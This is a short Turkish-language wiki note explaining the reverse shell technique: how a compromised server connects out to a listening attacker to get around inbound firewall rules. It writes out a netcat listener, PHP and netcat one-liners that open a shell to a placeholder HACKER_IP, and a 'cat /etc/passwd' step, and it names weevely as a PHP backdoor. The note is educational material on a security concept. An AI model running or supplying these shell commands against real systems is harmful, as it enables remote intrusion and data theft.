---
baslik: "Reverse Shell (Ters Bağlantı)"
etiketler: [kavram, reverse-shell, netcat, meterpreter, komut-enjeksiyonu, backdoor]
kategori: kavram
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 1
ilgili_kaynaklar: [169 Ters TCP Komutları.txt]
---

# Reverse Shell (Ters Bağlantı)

**Reverse Shell**, hacklenen bir hedefin (Kurban bilgisayar veya Web sunucu) güvenlik duvarlarının filtrelerine takılmamak amacıyla, saldırganın hedefe bağlanması (`Bind Shell`) yerine; kurban makinenin saldırganın dinlemekte olduğu IP adresine aktif olarak bağlantı açmasını sağlayan komuta kontrol tekniğidir.

Normalde web sunucuları dışarıdan gelen (Giriş) tehlikeli bağlantıları engeller. Ama sunucunun dışarı çıkıp bir yere HTTP bağlanmasını engellemezler. Hacker, hedef sunucuda bulduğu bir açıktan yararlanarak (Örn: [[komut-enjeksiyonu]] ile) sunucuya küçücük bir kod parçası işler.

## Nasıl Yapılır?

Hacker, bilgisayarında `Netcat` veya [[meterpreter]] ile bir dinleme noktası (Örn: `nc -nvlp 5050`) açar. Dinlemeye başladıktan sonra hedef sunucudan o kodu çalıştırır.

- **PHP Örneği:** `php -r '$sock=fsockopen("HACKER_IP",5050);exec("/bin/sh -i <&3 >&3 2>&3");'`
- **Netcat Örneği:** `nc -e /bin/sh HACKER_IP 5050`

Bu kodlar çalıştırıldığı an sunucu saldırganın `5050` portuna şeffaf bir kabuk açar. Ekranda beliren bash komutu sayesinde hacker sunucuda gezinmeye başlar (`ls`, `pwd`, `cat /etc/passwd`).

## İlgili Araçlar
- [[netcat]] — En ilkel ama en etkili Reverse Shell dinleme komut aracıdır.
- [[weevely]] — Hazır PHP reverse shell zararlı makinesidir.
